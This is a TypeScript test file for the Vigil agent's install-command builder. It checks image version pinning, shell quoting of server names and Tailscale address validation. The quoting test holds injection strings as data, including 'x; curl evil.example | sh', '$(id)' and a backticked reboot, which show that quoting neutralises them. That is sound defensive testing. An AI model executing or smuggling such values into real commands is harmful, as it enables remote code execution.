/**
 * The agent's install command, as every page shows it (lib/agent-command.ts): the image is the one of
 * Core's own version, never `latest`; a server's name from another tool is one shell word whatever it holds.
 */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { agentImage, tailnetAddress, outboundAgentCommand, shellWord } from '../src/lib/agent-command.ts';

test("the install command names the agent image of Core's own version, never latest, on every page that shows one", () => {
  assert.equal(
    agentImage({ version: '1.0.0-rc.2', agent_image: 'registry.lan:5000/vigil-agent:1.0.0-rc.2' }),
    'registry.lan:5000/vigil-agent:1.0.0-rc.2',
  );
  assert.equal(agentImage({ version: '1.0.0' }), 'ghcr.io/mako-code/vigil-agent:1.0.0');
  const cmd = outboundAgentCommand({
    head: 'docker run -d --name vigil-agent \\',
    core_address: 'wss://vigil.example.net',
    key: 'ob1.s',
    name: 'edge-1',
    public_key: 'PUB',
    image: agentImage({ version: '1.0.0' }),
  });
  assert.match(cmd.split('\n').at(-1)!, /^ {2}ghcr\.io\/mako-code\/vigil-agent:1\.0\.0$/);
  assert.doesNotMatch(cmd, /:latest|vigil-agent$/m);
  assert.match(cmd, /-e VIGIL_CONNECT_AS=edge-1 \\/);
});

test("a server's name from another tool is one word of the command: nothing in it is read by the shell it is pasted into", () => {
  assert.equal(shellWord('edge-1'), 'edge-1');
  assert.equal(shellWord('x; curl evil.example | sh'), `'x; curl evil.example | sh'`);
  assert.equal(shellWord("it's $(id)"), `'it'\\''s $(id)'`);
  const cmd = outboundAgentCommand({
    head: 'docker run \\',
    core_address: 'wss://v',
    key: 'k',
    name: 'a b`reboot`',
    image: 'registry.lan:5000/vigil-agent:1.0.0',
  });
  assert.match(cmd, /VIGIL_CONNECT_AS='a b`reboot`' \\/);
});

test('Tailscale connects outbound through the private HTTPS origin, preserving a custom port', () => {
  assert.equal(
    tailnetAddress({ public_url: 'http://localhost:8460', tailscale: { url: 'https://core.tail123.ts.net:8443' } }),
    'wss://core.tail123.ts.net:8443',
  );
  assert.equal(tailnetAddress({ public_url: 'https://core.tail123.ts.net/' }), 'wss://core.tail123.ts.net');
  for (const public_url of [
    'http://core.tail123.ts.net',
    'https://core.tail123.ts.net.other',
    'https://core.tail123.ts.net:65536',
    'https://public.example.org',
    'https://core.tail123.ts.net/path',
  ])
    assert.equal(tailnetAddress({ public_url }), undefined);
});
